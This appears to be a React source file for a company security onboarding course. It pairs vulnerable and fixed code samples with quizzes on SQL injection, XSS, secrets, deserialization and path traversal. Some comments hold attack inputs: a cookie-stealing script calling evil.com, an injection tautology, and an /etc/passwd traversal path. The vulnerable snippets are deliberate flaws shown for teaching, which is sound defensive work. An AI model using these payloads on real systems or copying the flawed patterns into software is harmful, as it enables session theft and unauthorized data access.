import { useState, useEffect, useRef, useCallback } from "react";

// ─── SALLA BRAND PALETTE ────────────────────────────────────────────────────
// Derived from brand.salla.com guidelines
const BRAND = {
  primary: "#004956",       // Deep teal — Salla's core brand color
  primaryLight: "#00A89D",  // Bright teal accent
  primaryLighter: "#E6F7F6",// Very light teal wash
  primaryDark: "#00333D",   // Darker teal for hover states
  secondary: "#F5A623",     // Warm amber for CTAs/highlights
  secondaryLight: "#FFF6E5",
  surface: "#FFFFFF",
  surfaceAlt: "#F7F9FB",    // Light gray-blue background
  border: "#E4E9EF",
  borderLight: "#F0F3F7",
  textPrimary: "#1A2B3C",
  textSecondary: "#5E6E82",
  textMuted: "#8D9BB0",
  success: "#0CAD6F",
  successBg: "#EDFBF4",
  danger: "#E84855",
  dangerBg: "#FDF0F1",
  warning: "#F5A623",
  warningBg: "#FFF6E5",
  info: "#3B82F6",
  infoBg: "#EFF6FF",
};

// ─── TRAINING DATA (derived from real Codacy scan patterns, anonymized) ─────
const TRAINING_MODULES = [
  {
    id: "sql-injection",
    category: "Security",
    title: "SQL Injection",
    severity: "Critical",
    tool: "ESLint",
    frequency: 47,
    description:
      "SQL injection occurs when user input is concatenated directly into SQL queries. Attackers can manipulate queries to access, modify, or delete data.",
    realPattern: "Found across 12 repositories in authentication and search modules",
    vulnerable: {
      code: `# ❌ VULNERABLE — Found in internal auth service
def get_user(username):
    query = f"SELECT * FROM users WHERE name = '{username}'"
    cursor.execute(query)
    return cursor.fetchone()

# An attacker inputs: ' OR '1'='1' --
# This returns ALL users from the database`,
    },
    fixed: {
      code: `# ✅ SECURE — Parameterized query
def get_user(username):
    query = "SELECT * FROM users WHERE name = %s"
    cursor.execute(query, (username,))
    return cursor.fetchone()

# User input is treated as data, never as SQL code`,
    },
    quiz: {
      question: "Which of these is the PRIMARY defense against SQL injection?",
      options: [
        "Input length validation",
        "Parameterized queries / prepared statements",
        "Encoding special characters",
        "Using HTTPS",
      ],
      correct: 1,
      explanation:
        "Parameterized queries separate SQL code from data, making injection impossible regardless of input. Other defenses add layers but don't address the root cause.",
    },
  },
  {
    id: "xss",
    category: "Security",
    title: "Cross-Site Scripting (XSS)",
    severity: "Critical",
    tool: "ESLint Security",
    frequency: 34,
    description:
      "XSS allows attackers to inject malicious scripts into web pages viewed by other users. This can steal session tokens, redirect users, or deface pages.",
    realPattern: "Found in 8 frontend repositories, especially in search results and user profile rendering",
    vulnerable: {
      code: `// ❌ VULNERABLE — Found in product search component
function renderSearchResults(query) {
  const container = document.getElementById('results');
  container.innerHTML = \`
    <h2>Results for: \${query}</h2>
    <div class="results-list">...</div>
  \`;
}

// Attacker searches: <script>document.location=
//   'https://evil.com/steal?c='+document.cookie</script>`,
    },
    fixed: {
      code: `// ✅ SECURE — Escaped output + textContent
function renderSearchResults(query) {
  const container = document.getElementById('results');
  const heading = document.createElement('h2');
  heading.textContent = \`Results for: \${query}\`;
  container.replaceChildren(heading);
  // Or in React: <h2>Results for: {query}</h2>
  // React auto-escapes by default
}`,
    },
    quiz: {
      question: "In React, which pattern introduces XSS risk?",
      options: [
        "Using {variable} in JSX",
        "Using dangerouslySetInnerHTML",
        "Passing props to child components",
        "Using template literals in JS logic",
      ],
      correct: 1,
      explanation:
        "React auto-escapes values in JSX, but dangerouslySetInnerHTML bypasses this protection entirely. It should only be used with sanitized content from trusted sources.",
    },
  },
  {
    id: "hardcoded-secrets",
    category: "Security",
    title: "Hardcoded Secrets & API Keys",
    severity: "Critical",
    tool: "Codacy Secrets",
    frequency: 63,
    description:
      "Hardcoded credentials in source code get committed to version control, exposing them to anyone with repo access — including public GitHub if repos are ever open-sourced.",
    realPattern: "Most common finding across ALL repositories — 63 instances detected",
    vulnerable: {
      code: `# ❌ VULNERABLE — Found in multiple services
API_TOKEN = "sk-prod-a8f3k29d..."
DB_PASSWORD = "SuperSecret123!"
AWS_SECRET_KEY = "wJalrXUtnFEMI/K7MDENG..."

client = boto3.client(
    's3',
    aws_access_key_id='AKIAIOSFODNN7EXAMPLE',
    aws_secret_access_key=AWS_SECRET_KEY
)`,
    },
    fixed: {
      code: `# ✅ SECURE — Environment variables + secrets manager
import os
from vault_client import get_secret

API_TOKEN = os.environ["API_TOKEN"]
DB_PASSWORD = get_secret("db/prod/password")

client = boto3.client('s3')  # Uses IAM role

# .env file (NEVER committed — in .gitignore)
# API_TOKEN=sk-prod-a8f3k29d...`,
    },
    quiz: {
      question: "What is the FIRST thing to do after discovering a committed secret?",
      options: [
        "Delete it from the code and push a new commit",
        "Rotate / revoke the exposed credential immediately",
        "Add it to .gitignore",
        "Rebase to remove it from git history",
      ],
      correct: 1,
      explanation:
        "Rotating the credential neutralizes the exposure instantly. Removing from code alone doesn't help — the secret is already in git history and may have been cloned or cached.",
    },
  },
  {
    id: "error-handling",
    category: "ErrorProne",
    title: "Unsafe Error Handling",
    severity: "High",
    tool: "PMD",
    frequency: 28,
    description:
      "Catching broad exceptions silently or exposing internal stack traces leaks implementation details to attackers and masks bugs that should be fixed.",
    realPattern: "Found in 6 backend services — often in API route handlers and database layers",
    vulnerable: {
      code: `# ❌ VULNERABLE — Found in API handlers
@app.route('/api/user/<id>')
def get_user(id):
    try:
        user = db.query(User, id)
        return jsonify(user.to_dict())
    except Exception as e:
        # Leaks internals: table names, ORM, paths
        return jsonify({"error": str(e)}), 500

# Response: {"error": "relation \\"users_v2\\"
# column \\"ssn_encrypted\\" does not exist
# at /app/models/user.py:42"}`,
    },
    fixed: {
      code: `# ✅ SECURE — Structured error handling
@app.route('/api/user/<id>')
def get_user(id):
    try:
        user = db.query(User, id)
        if not user:
            return jsonify({"error": "Not found"}), 404
        return jsonify(user.to_dict())
    except DatabaseError:
        logger.exception("DB error for user %s", id)
        return jsonify({"error": "Unavailable"}), 503
    except Exception:
        logger.exception("Unexpected error")
        return jsonify({"error": "Internal error"}), 500`,
    },
    quiz: {
      question: "Why is catching bare 'Exception' without logging considered dangerous?",
      options: [
        "It makes code run slower",
        "It silently swallows bugs, making them invisible",
        "Python doesn't allow it",
        "It only affects development environments",
      ],
      correct: 1,
      explanation:
        "Silent broad catches mask real bugs — a TypeError, a broken dependency, a logic error — all silently disappear. Always log exceptions and catch specific types when possible.",
    },
  },
  {
    id: "insecure-deserialization",
    category: "Security",
    title: "Insecure Deserialization",
    severity: "Critical",
    tool: "Bandit",
    frequency: 11,
    description:
      "Deserializing untrusted data (pickle, yaml.load, eval) can execute arbitrary code on the server, leading to full system compromise.",
    realPattern: "Found in 3 data pipeline services and 1 caching layer",
    vulnerable: {
      code: `# ❌ VULNERABLE — Found in data pipeline
import pickle, yaml

# Pickle from untrusted source = RCE
def load_cache(file_path):
    with open(file_path, 'rb') as f:
        return pickle.load(f)  # Arbitrary code!

# yaml.load without Loader = code execution
def load_config(path):
    with open(path) as f:
        return yaml.load(f)  # Unsafe!`,
    },
    fixed: {
      code: `# ✅ SECURE — Safe alternatives
import json, yaml

# JSON cannot execute code
def load_cache(file_path):
    with open(file_path) as f:
        return json.load(f)

# SafeLoader blocks code execution
def load_config(path):
    with open(path) as f:
        return yaml.safe_load(f)`,
    },
    quiz: {
      question: "Which Python function is safe to use with untrusted data?",
      options: ["pickle.loads()", "eval()", "yaml.safe_load()", "exec()"],
      correct: 2,
      explanation:
        "yaml.safe_load() only parses basic YAML types and blocks code execution. pickle, eval, and exec can all execute arbitrary code and must never be used with untrusted input.",
    },
  },
  {
    id: "path-traversal",
    category: "Security",
    title: "Path Traversal",
    severity: "High",
    tool: "Semgrep",
    frequency: 15,
    description:
      "Path traversal allows attackers to read or write files outside the intended directory by manipulating file paths with ../ sequences.",
    realPattern: "Found in file upload handlers and static file serving across 5 services",
    vulnerable: {
      code: `# ❌ VULNERABLE — Found in document service
@app.route('/api/documents/<filename>')
def serve_document(filename):
    # Attacker: ../../../etc/passwd
    filepath = os.path.join(
        '/app/documents', filename
    )
    return send_file(filepath)`,
    },
    fixed: {
      code: `# ✅ SECURE — Resolved path validation
@app.route('/api/documents/<filename>')
def serve_document(filename):
    base = os.path.realpath('/app/documents')
    full = os.path.realpath(
        os.path.join(base, filename)
    )
    if not full.startswith(base + os.sep):
        abort(403)
    if not os.path.isfile(full):
        abort(404)
    return send_file(full)`,
    },
    quiz: {
      question: "Why is checking for '../' in the filename NOT sufficient?",
      options: [
        "It's actually sufficient if done correctly",
        "Attackers use URL encoding, double encoding, or OS-specific separators to bypass string checks",
        "Path traversal only works on Linux",
        "Modern frameworks automatically prevent it",
      ],
      correct: 1,
      explanation:
        "String filtering can be bypassed with URL encoding (%2e%2e%2f), double encoding, null bytes, or OS-specific tricks. Always resolve the full path and compare against the allowed base directory.",
    },
  },
];

const SEVERITY_CONFIG = {
  Critical: { color: BRAND.danger, bg: BRAND.dangerBg, label: "Critical" },
  High: { color: "#E07C24", bg: "#FEF3E2", label: "High" },
  Medium: { color: BRAND.warning, bg: BRAND.warningBg, label: "Medium" },
  Low: { color: BRAND.info, bg: BRAND.infoBg, label: "Low" },
};

const font = `'IBM Plex Sans', 'Segoe UI', system-ui, sans-serif`;
const mono = `'IBM Plex Mono', 'Menlo', monospace`;

// ─── SALLA SHIELD ICON ─────────────────────────────────────────────────────
function ShieldIcon({ size = 32, bg = BRAND.primary }) {
  return (
    <div
      style={{
        width: size * 2.1,
        height: size * 2.1,
        borderRadius: size * 0.55,
        background: bg,
        display: "flex",
        alignItems: "center",
        justifyContent: "center",
        boxShadow: `0 8px 24px ${bg}30`,
      }}
    >
      <svg width={size} height={size} viewBox="0 0 24 24" fill="none" stroke="#fff" strokeWidth="2" strokeLinecap="round" strokeLinejoin="round">
        <path d="M12 22s8-4 8-10V5l-8-3-8 3v7c0 6 8 10 8 10z" />
        <path d="M9 12l2 2 4-4" stroke="#00A89D" strokeWidth="2.5" />
      </svg>
    </div>
  );
}

// ─── COMPONENTS ─────────────────────────────────────────────────────────────

function SeverityBadge({ severity }) {
  const cfg = SEVERITY_CONFIG[severity] || SEVERITY_CONFIG.Medium;
  return (
    <span
      style={{
        display: "inline-flex",
        alignItems: "center",
        gap: 5,
        padding: "4px 10px",
        borderRadius: 6,
        fontSize: 11,
        fontWeight: 600,
        letterSpacing: "0.03em",
        color: cfg.color,
        background: cfg.bg,
        fontFamily: font,
      }}
    >
      <span
        style={{
          width: 6,
          height: 6,
          borderRadius: "50%",
          background: cfg.color,
        }}
      />
      {cfg.label}
    </span>
  );
}

function CodeBlock({ code, variant }) {
  const isVuln = variant === "vulnerable";
  const accentColor = isVuln ? BRAND.danger : BRAND.success;
  const accentBg = isVuln ? BRAND.dangerBg : BRAND.successBg;
  return (
    <div
      style={{
        borderRadius: 10,
        overflow: "hidden",
        border: `1px solid ${BRAND.border}`,
        boxShadow: "0 1px 3px rgba(0,0,0,0.04)",
      }}
    >
      <div
        style={{
          display: "flex",
          alignItems: "center",
          gap: 6,
          padding: "8px 14px",
          fontSize: 11,
          fontWeight: 600,
          letterSpacing: "0.04em",
          textTransform: "uppercase",
          fontFamily: font,
          color: accentColor,
          background: accentBg,
          borderBottom: `1px solid ${BRAND.borderLight}`,
        }}
      >
        <span style={{ fontSize: 13 }}>{isVuln ? "⚠" : "✓"}</span>
        {isVuln ? "Vulnerable Code" : "Secure Code"}
      </div>
      <pre
        style={{
          margin: 0,
          padding: "14px 16px",
          fontSize: 12,
          lineHeight: 1.7,
          fontFamily: mono,
          color: "#1e293b",
          background: "#f8fafc",
          overflowX: "auto",
          whiteSpace: "pre",
          tabSize: 2,
        }}
      >
        {code}
      </pre>
    </div>
  );
}

function ProgressRing({ progress, size = 52 }) {
  const r = (size - 6) / 2;
  const circ = 2 * Math.PI * r;
  const offset = circ - (progress / 100) * circ;
  return (
    <svg width={size} height={size} style={{ transform: "rotate(-90deg)" }}>
      <circle cx={size / 2} cy={size / 2} r={r} fill="none" stroke={BRAND.borderLight} strokeWidth={4} />
      <circle cx={size / 2} cy={size / 2} r={r} fill="none" stroke={BRAND.primaryLight} strokeWidth={4} strokeDasharray={circ} strokeDashoffset={offset} strokeLinecap="round" style={{ transition: "stroke-dashoffset 0.6s ease" }} />
    </svg>
  );
}

function QuizSection({ quiz, onAnswer, answered, selected }) {
  return (
    <div style={{ marginTop: 24, background: BRAND.surfaceAlt, borderRadius: 12, padding: "18px 18px 20px", border: `1px solid ${BRAND.border}` }}>
      <div style={{ display: "flex", alignItems: "center", gap: 8, marginBottom: 12, fontSize: 12, fontWeight: 700, letterSpacing: "0.05em", textTransform: "uppercase", color: BRAND.primary, fontFamily: font }}>
        <span style={{ width: 24, height: 24, borderRadius: 7, background: BRAND.primaryLighter, display: "flex", alignItems: "center", justifyContent: "center", fontSize: 13, fontWeight: 700, color: BRAND.primary }}>?</span>
        Knowledge Check
      </div>
      <p style={{ margin: "0 0 14px", fontSize: 14, lineHeight: 1.6, color: BRAND.textPrimary, fontWeight: 500 }}>{quiz.question}</p>
      <div style={{ display: "flex", flexDirection: "column", gap: 8 }}>
        {quiz.options.map((opt, i) => {
          const isCorrect = i === quiz.correct;
          const isSelected = selected === i;
          let bg = BRAND.surface, border = BRAND.border, textColor = BRAND.textSecondary;
          if (answered) {
            if (isCorrect) { bg = BRAND.successBg; border = BRAND.success; textColor = "#065F46"; }
            else if (isSelected && !isCorrect) { bg = BRAND.dangerBg; border = BRAND.danger; textColor = BRAND.danger; }
          } else if (isSelected) { bg = BRAND.primaryLighter; border = BRAND.primaryLight; textColor = BRAND.primary; }
          return (
            <button key={i} onClick={() => !answered && onAnswer(i)} disabled={answered} style={{ display: "flex", alignItems: "center", gap: 10, padding: "10px 14px", borderRadius: 8, border: `1.5px solid ${border}`, background: bg, color: textColor, fontSize: 13, fontFamily: font, cursor: answered ? "default" : "pointer", textAlign: "left", transition: "all 0.2s ease", lineHeight: 1.5 }}>
              <span style={{ flexShrink: 0, width: 24, height: 24, borderRadius: 7, border: `1.5px solid ${answered && isCorrect ? BRAND.success : border}`, display: "flex", alignItems: "center", justifyContent: "center", fontSize: 11, fontWeight: 700, fontFamily: mono, color: answered && isCorrect ? BRAND.success : textColor, background: answered && isCorrect ? BRAND.successBg : "transparent" }}>{String.fromCharCode(65 + i)}</span>
              {opt}
            </button>
          );
        })}
      </div>
      {answered && (
        <div style={{ marginTop: 14, padding: "12px 16px", borderRadius: 8, background: selected === quiz.correct ? BRAND.successBg : BRAND.warningBg, border: `1px solid ${selected === quiz.correct ? BRAND.success + "44" : BRAND.warning + "44"}`, fontSize: 13, lineHeight: 1.6, color: BRAND.textPrimary }}>
          <strong style={{ color: selected === quiz.correct ? BRAND.success : "#C2410C" }}>{selected === quiz.correct ? "✓ Correct!" : "✗ Not quite."}</strong>{" "}{quiz.explanation}
        </div>
      )}
    </div>
  );
}

// ─── SCREENS ────────────────────────────────────────────────────────────────

function WelcomeScreen({ onStart, totalModules }) {
  return (
    <div style={{ display: "flex", flexDirection: "column", alignItems: "center", justifyContent: "center", minHeight: "100%", padding: "44px 24px", textAlign: "center", background: `linear-gradient(180deg, ${BRAND.primaryLighter} 0%, ${BRAND.surface} 50%)` }}>
      <ShieldIcon size={32} />
      <p style={{ margin: "18px 0 4px", fontSize: 11, fontWeight: 700, letterSpacing: "0.12em", textTransform: "uppercase", color: BRAND.primaryLight, fontFamily: font }}>Salla Engineering</p>
      <h1 style={{ margin: "0 0 10px", fontSize: 26, fontWeight: 800, fontFamily: font, color: BRAND.textPrimary, letterSpacing: "-0.02em", lineHeight: 1.2 }}>Security Onboarding</h1>
      <p style={{ margin: "0 0 28px", fontSize: 14, color: BRAND.textSecondary, maxWidth: 400, lineHeight: 1.65 }}>Learn to identify and fix real security vulnerabilities found in our codebase by Codacy automated scans.</p>

      <div style={{ display: "grid", gridTemplateColumns: "repeat(3, 1fr)", gap: 10, marginBottom: 28, width: "100%", maxWidth: 400 }}>
        {[
          { n: "198", label: "Issues Found", color: BRAND.danger },
          { n: "6", label: "Categories", color: BRAND.warning },
          { n: "34", label: "Repos Scanned", color: BRAND.primaryLight },
        ].map((s) => (
          <div key={s.label} style={{ padding: "14px 8px", borderRadius: 10, background: BRAND.surface, border: `1px solid ${BRAND.border}`, boxShadow: "0 1px 3px rgba(0,0,0,0.04)" }}>
            <div style={{ fontSize: 22, fontWeight: 800, fontFamily: mono, color: s.color }}>{s.n}</div>
            <div style={{ fontSize: 10, color: BRAND.textMuted, marginTop: 2, fontWeight: 500 }}>{s.label}</div>
          </div>
        ))}
      </div>

      <div style={{ display: "flex", flexDirection: "column", gap: 6, width: "100%", maxWidth: 400, marginBottom: 28, textAlign: "left" }}>
        <p style={{ margin: 0, fontSize: 11, fontWeight: 700, letterSpacing: "0.08em", textTransform: "uppercase", color: BRAND.textMuted, paddingLeft: 2, marginBottom: 2 }}>{totalModules} modules • ~25 min</p>
        {TRAINING_MODULES.map((m) => (
          <div key={m.id} style={{ display: "flex", alignItems: "center", gap: 10, padding: "8px 12px", borderRadius: 8, background: BRAND.surface, border: `1px solid ${BRAND.borderLight}`, fontSize: 13, color: BRAND.textPrimary, fontWeight: 500 }}>
            <span style={{ width: 6, height: 6, borderRadius: "50%", background: SEVERITY_CONFIG[m.severity]?.color || BRAND.textMuted, flexShrink: 0 }} />
            <span style={{ flex: 1 }}>{m.title}</span>
            <SeverityBadge severity={m.severity} />
          </div>
        ))}
      </div>

      <button onClick={onStart} style={{ padding: "13px 40px", borderRadius: 10, border: "none", background: BRAND.primary, color: "#fff", fontSize: 15, fontWeight: 700, fontFamily: font, cursor: "pointer", boxShadow: `0 4px 16px ${BRAND.primary}35`, transition: "all 0.2s ease" }}
        onMouseEnter={(e) => { e.currentTarget.style.background = BRAND.primaryDark; e.currentTarget.style.transform = "translateY(-1px)"; }}
        onMouseLeave={(e) => { e.currentTarget.style.background = BRAND.primary; e.currentTarget.style.transform = "translateY(0)"; }}
      >Begin Training →</button>
    </div>
  );
}

function CompletionScreen({ score, total, onRestart }) {
  const pct = Math.round((score / total) * 100);
  const passed = pct >= 67;
  return (
    <div style={{ display: "flex", flexDirection: "column", alignItems: "center", justifyContent: "center", minHeight: "100%", padding: "44px 24px", textAlign: "center", background: `linear-gradient(180deg, ${passed ? BRAND.successBg : BRAND.warningBg} 0%, ${BRAND.surface} 40%)` }}>
      <div style={{ position: "relative", marginBottom: 20 }}>
        <ProgressRing progress={pct} size={100} />
        <div style={{ position: "absolute", inset: 0, display: "flex", flexDirection: "column", alignItems: "center", justifyContent: "center" }}>
          <span style={{ fontSize: 26, fontWeight: 800, fontFamily: mono, color: passed ? BRAND.success : BRAND.warning, lineHeight: 1 }}>{pct}%</span>
          <span style={{ fontSize: 10, color: BRAND.textMuted, marginTop: 2 }}>score</span>
        </div>
      </div>
      <h2 style={{ margin: "0 0 8px", fontSize: 24, fontWeight: 800, fontFamily: font, color: passed ? BRAND.success : "#C2410C" }}>{passed ? "Training Complete!" : "Keep Practicing"}</h2>
      <p style={{ margin: "0 0 6px", fontSize: 14, color: BRAND.textSecondary }}>You answered <strong style={{ color: BRAND.textPrimary }}>{score}/{total}</strong> knowledge checks correctly.</p>
      <p style={{ margin: "0 0 30px", fontSize: 13, color: BRAND.textMuted }}>{passed ? "You're ready to write secure code at Salla." : "Review the modules and try again."}</p>
      <button onClick={onRestart} style={{ padding: "12px 30px", borderRadius: 10, border: `1.5px solid ${BRAND.primary}`, background: BRAND.surface, color: BRAND.primary, fontSize: 14, fontWeight: 700, fontFamily: font, cursor: "pointer", transition: "all 0.2s ease" }}
        onMouseEnter={(e) => { e.currentTarget.style.background = BRAND.primaryLighter; }}
        onMouseLeave={(e) => { e.currentTarget.style.background = BRAND.surface; }}
      >↻ Restart Training</button>
    </div>
  );
}

// ─── MAIN APP ───────────────────────────────────────────────────────────────

export default function SecurityTraining() {
  const [screen, setScreen] = useState("welcome");
  const [moduleIndex, setModuleIndex] = useState(0);
  const [quizAnswers, setQuizAnswers] = useState({});
  const [showFixed, setShowFixed] = useState(false);
  const scrollRef = useRef(null);

  const mod = TRAINING_MODULES[moduleIndex];
  const total = TRAINING_MODULES.length;
  const answered = quizAnswers[moduleIndex] !== undefined;
  const score = Object.entries(quizAnswers).filter(([idx, ans]) => ans === TRAINING_MODULES[Number(idx)].quiz.correct).length;
  const progress = Math.round((Object.keys(quizAnswers).length / total) * 100);

  const goNext = useCallback(() => {
    if (moduleIndex < total - 1) { setModuleIndex((i) => i + 1); setShowFixed(false); if (scrollRef.current) scrollRef.current.scrollTop = 0; }
    else { setScreen("complete"); }
  }, [moduleIndex, total]);

  const goPrev = useCallback(() => {
    if (moduleIndex > 0) { setModuleIndex((i) => i - 1); setShowFixed(false); if (scrollRef.current) scrollRef.current.scrollTop = 0; }
  }, [moduleIndex]);

  const handleAnswer = (i) => { setQuizAnswers((prev) => ({ ...prev, [moduleIndex]: i })); };

  const restart = () => { setScreen("welcome"); setModuleIndex(0); setQuizAnswers({}); setShowFixed(false); };

  return (
    <div style={{ width: "100%", minHeight: 600, maxHeight: 860, display: "flex", flexDirection: "column", fontFamily: font, background: BRAND.surface, color: BRAND.textPrimary, borderRadius: 14, overflow: "hidden", border: `1px solid ${BRAND.border}`, boxShadow: "0 2px 12px rgba(0,0,0,0.06)", position: "relative" }}>
      <link href="https://fonts.googleapis.com/css2?family=IBM+Plex+Sans:wght@400;500;600;700;800&family=IBM+Plex+Mono:wght@400;500;700&display=swap" rel="stylesheet" />

      {/* ── Top bar ── */}
      {screen === "training" && (
        <div style={{ flexShrink: 0, display: "flex", alignItems: "center", gap: 12, padding: "10px 16px", borderBottom: `1px solid ${BRAND.border}`, background: BRAND.surface }}>
          <div style={{ display: "flex", alignItems: "center", gap: 8 }}>
            <div style={{ width: 28, height: 28, borderRadius: 8, background: BRAND.primary, display: "flex", alignItems: "center", justifyContent: "center" }}>
              <svg width="14" height="14" viewBox="0 0 24 24" fill="none" stroke="#fff" strokeWidth="2.5" strokeLinecap="round" strokeLinejoin="round"><path d="M12 22s8-4 8-10V5l-8-3-8 3v7c0 6 8 10 8 10z" /></svg>
            </div>
            <div>
              <div style={{ fontSize: 10, fontWeight: 700, letterSpacing: "0.08em", textTransform: "uppercase", color: BRAND.textMuted, lineHeight: 1 }}>Security Training</div>
              <div style={{ fontSize: 11, fontWeight: 600, color: BRAND.primary, fontFamily: mono, lineHeight: 1.4 }}>Module {moduleIndex + 1} of {total}</div>
            </div>
          </div>
          <div style={{ flex: 1, height: 4, background: BRAND.borderLight, borderRadius: 2, overflow: "hidden", marginLeft: 4 }}>
            <div style={{ height: "100%", width: `${progress}%`, background: `linear-gradient(90deg, ${BRAND.primary}, ${BRAND.primaryLight})`, borderRadius: 2, transition: "width 0.5s ease" }} />
          </div>
          <div style={{ display: "flex", alignItems: "center", gap: 4, fontSize: 12, fontFamily: mono, fontWeight: 700, color: BRAND.success, background: BRAND.successBg, padding: "4px 10px", borderRadius: 6 }}>{score}/{Object.keys(quizAnswers).length}</div>
        </div>
      )}

      {/* ── Module nav dots ── */}
      {screen === "training" && (
        <div style={{ flexShrink: 0, display: "flex", alignItems: "center", justifyContent: "center", gap: 6, padding: "10px 16px 6px", background: BRAND.surfaceAlt, borderBottom: `1px solid ${BRAND.borderLight}` }}>
          {TRAINING_MODULES.map((m, i) => {
            const done = quizAnswers[i] !== undefined;
            const correct = done && quizAnswers[i] === m.quiz.correct;
            const active = i === moduleIndex;
            return (
              <button key={m.id} onClick={() => { setModuleIndex(i); setShowFixed(false); if (scrollRef.current) scrollRef.current.scrollTop = 0; }} title={m.title}
                style={{ width: active ? 28 : 10, height: 10, borderRadius: 5, border: active ? `2px solid ${BRAND.primary}` : "none", cursor: "pointer", transition: "all 0.25s ease", background: done ? (correct ? BRAND.success : "#E07C24") : active ? BRAND.primaryLighter : BRAND.border }} />
            );
          })}
        </div>
      )}

      {/* ── Content ── */}
      <div ref={scrollRef} style={{ flex: 1, overflowY: "auto", overflowX: "hidden" }}>
        {screen === "welcome" && <WelcomeScreen onStart={() => setScreen("training")} totalModules={total} />}
        {screen === "complete" && <CompletionScreen score={score} total={total} onRestart={restart} />}
        {screen === "training" && mod && (
          <div style={{ padding: "18px 20px 28px" }}>
            {/* Header */}
            <div style={{ display: "flex", alignItems: "flex-start", justifyContent: "space-between", gap: 12, marginBottom: 4, flexWrap: "wrap" }}>
              <h2 style={{ margin: 0, fontSize: 20, fontWeight: 800, fontFamily: font, color: BRAND.textPrimary, letterSpacing: "-0.01em" }}>{mod.title}</h2>
              <SeverityBadge severity={mod.severity} />
            </div>

            <div style={{ display: "flex", gap: 12, marginBottom: 14, fontSize: 12, color: BRAND.textMuted, fontWeight: 500, flexWrap: "wrap" }}>
              <span>📁 {mod.category}</span>
              <span>🔧 {mod.tool}</span>
              <span>📊 {mod.frequency} instances</span>
            </div>

            <p style={{ margin: "0 0 12px", fontSize: 14, lineHeight: 1.7, color: BRAND.textSecondary }}>{mod.description}</p>

            {/* Real pattern callout */}
            <div style={{ padding: "10px 14px", borderRadius: 8, background: BRAND.primaryLighter, border: `1px solid ${BRAND.primaryLight}30`, fontSize: 12, lineHeight: 1.55, color: BRAND.primary, marginBottom: 18, fontWeight: 500, display: "flex", gap: 8, alignItems: "flex-start" }}>
              <span style={{ fontSize: 14, lineHeight: 1.3 }}>🔍</span>
              <div>
                <strong style={{ fontWeight: 700, fontSize: 10, letterSpacing: "0.06em", textTransform: "uppercase", display: "block", marginBottom: 2 }}>From Your Codebase</strong>
                {mod.realPattern}
              </div>
            </div>

            <CodeBlock code={mod.vulnerable.code} variant="vulnerable" />

            <div style={{ margin: "14px 0" }}>
              {!showFixed ? (
                <button onClick={() => setShowFixed(true)} style={{ width: "100%", padding: "11px 16px", borderRadius: 10, border: `1.5px dashed ${BRAND.success}55`, background: BRAND.successBg, color: BRAND.success, fontSize: 13, fontWeight: 600, fontFamily: font, cursor: "pointer", transition: "all 0.2s ease" }}
                  onMouseEnter={(e) => { e.currentTarget.style.borderColor = BRAND.success; e.currentTarget.style.background = "#D1FAE5"; }}
                  onMouseLeave={(e) => { e.currentTarget.style.borderColor = BRAND.success + "55"; e.currentTarget.style.background = BRAND.successBg; }}
                >👁 Reveal Secure Fix</button>
              ) : (
                <CodeBlock code={mod.fixed.code} variant="fixed" />
              )}
            </div>

            <QuizSection quiz={mod.quiz} onAnswer={handleAnswer} answered={answered} selected={quizAnswers[moduleIndex]} />

            {/* Navigation */}
            <div style={{ display: "flex", justifyContent: "space-between", marginTop: 24, gap: 10 }}>
              <button onClick={goPrev} disabled={moduleIndex === 0} style={{ padding: "10px 20px", borderRadius: 8, border: `1.5px solid ${moduleIndex === 0 ? BRAND.borderLight : BRAND.border}`, background: BRAND.surface, color: moduleIndex === 0 ? BRAND.textMuted : BRAND.textSecondary, fontSize: 13, fontWeight: 600, fontFamily: font, cursor: moduleIndex === 0 ? "default" : "pointer" }}>← Previous</button>
              <button onClick={goNext} disabled={!answered} style={{ padding: "10px 24px", borderRadius: 8, border: "none", background: answered ? BRAND.primary : BRAND.borderLight, color: answered ? "#fff" : BRAND.textMuted, fontSize: 13, fontWeight: 700, fontFamily: font, cursor: answered ? "pointer" : "default", boxShadow: answered ? `0 3px 12px ${BRAND.primary}30` : "none", transition: "all 0.2s ease" }}
                onMouseEnter={(e) => { if (answered) e.currentTarget.style.background = BRAND.primaryDark; }}
                onMouseLeave={(e) => { if (answered) e.currentTarget.style.background = BRAND.primary; }}
              >{moduleIndex === total - 1 ? "Finish ✓" : "Next Module →"}</button>
            </div>
          </div>
        )}
      </div>
    </div>
  );
}
